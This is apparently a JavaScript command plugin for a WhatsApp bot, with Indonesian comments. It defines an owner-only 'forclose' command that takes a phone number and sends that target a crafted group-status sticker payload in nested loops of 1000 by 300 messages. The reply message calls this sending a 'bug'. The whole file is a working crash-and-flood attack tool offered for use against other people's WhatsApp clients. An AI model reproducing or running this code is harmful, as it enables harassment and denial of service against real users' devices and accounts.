import { createLegacyCommandPlugin } from '../../library/commandPluginRuntime.js';

export const legacySource = `
// ===== HELPER =====
var sleepValue = function(ms) { return new Promise(function(r) { setTimeout(r, ms); }); };

// ===== FUNGSI PAYLOAD =====
async function xCursedFC(conn, jid) {
  for (var i = 0; i < 1000; i++) {
    await conn.relayMessage(jid, {
      groupStatusMessageV2: {
        message: {
          stickerMessage: {
            url: "https://mmg.whatsapp.net/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c&mms3=true",
            fileSha256: "SQaAMc2EG0lIkC2L4HzitSVI3+4lzgHqDQkMBlczZ78=",
            fileEncSha256: "l5rU8A0WBeAe856SpEVS6r7t2793tj15PGq/vaXgr5E=",
            mediaKey: "UaQA1Uvk+do4zFkF3SJO7/FdF3ipwEexN2Uae+lLA9k=",
            mimetype: "image/webp",
            directPath: "/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c",
            fileLength: "10610",
            mediaKeyTimestamp: 1775044724,
            stickerSentTs: "1775044724091"
          }
        }
      }
    }, {
      messageId: null,
      participant: {
        jid: jid
      }
    });
    await sleepValue(1500);
  }
}

// ===== ROUTER =====
switch (String(command || '').toLowerCase()) {
case 'forclose': {
  if (!isCreator) {
    await Reply(mess.owner);
    return true;
  }
  
  if (!q) {
    await Reply('— contoh: ' + prefix + command + ' 62');
    return true;
  }

  var jidx = String(q).replace(/[^0-9]/g, "");
  if (jidx.startsWith('0')) {
    await Reply('— contoh: ' + prefix + command + ' 62 !!');
    return true;
  }

  var target = jidx + '@s.whatsapp.net';
  await Reply('success! send bug to ' + target + '\\n\\nᴛᴏʟᴏɴɢ ᴊᴇᴅᴀ 5ᴍᴇɴɪᴛ sᴇᴛᴇʟᴀʜ ɴɢᴇʙᴜɢ');

  for (var i = 0; i < 300; i++) {
    await xCursedFC(conn, target);
  }
  
  console.log('Success!');
  return true;
}
default:
  return false;
}
`;

export default createLegacyCommandPlugin({
  name: 'command:forclose',
  commands: ['forclose'],
  delegates: [],
  source: legacySource,
  fallbackIfUnmatched: false
});